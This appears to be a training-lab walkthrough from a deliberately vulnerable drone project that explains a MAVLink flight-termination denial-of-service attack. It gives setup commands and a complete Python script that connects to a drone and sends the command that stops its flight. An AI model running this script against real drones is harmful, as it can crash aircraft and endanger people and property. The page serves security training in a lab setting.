# Flight Termination

**Category:** Denial of Service

**Tagline:** *Forcefully terminate the drone's flight.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Flight-Termination)

---

## Description

The Flight Termination attack involves sending a MAVLink command to the drone instructing it to immediately halt its current operation. This typically results in an abrupt landing, loss of control, or crash. It exploits the `MAV_CMD_DO_FLIGHTTERMINATION` command available in most MAVLink-enabled autopilot stacks.

---

## Resources

- [MAVLink Protocol](https://mavlink.io/en/)
- [MAVLink Commands](https://mavlink.io/en/messages/common.html#mav_commands)

---

## Solution Guide

### Step 1. Setup

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink
```

### Step 2. Create the Script

Save the following code as `flight_termination.py`:

```python
from pymavlink import mavutil
import sys

def connect_drone(target_ip, target_port):
    master = mavutil.mavlink_connection(f'tcp:{target_ip}:{target_port}')
    master.wait_heartbeat()
    print(f"Connected: system {master.target_system}, component {master.target_component}")
    return master

def send_flight_termination(master):
    master.mav.command_long_send(
        master.target_system,
        master.target_component,
        mavutil.mavlink.MAV_CMD_DO_FLIGHTTERMINATION,
        0,          # Confirmation
        1,          # param1: 1 = terminate
        0, 0, 0, 0, 0, 0
    )
    print("Flight termination command sent!")

if __name__ == '__main__':
    target_ip = sys.argv[1] if len(sys.argv) > 1 else '10.13.0.3'
    target_port = int(sys.argv[2]) if len(sys.argv) > 2 else 5760

    master = connect_drone(target_ip, target_port)
    send_flight_termination(master)

    # Verify with heartbeat
    msg = master.recv_match(type='HEARTBEAT', blocking=True, timeout=3)
    if msg:
        print(f"Drone system status: {msg.system_status}")
```

### Step 3. Run the Script

```bash
python3 flight_termination.py 10.13.0.3 5760
```

### ⚠️ Warning

This attack immediately terminates the drone's flight systems. In a real-world scenario this would cause the drone to crash. Use only in authorized testing environments.
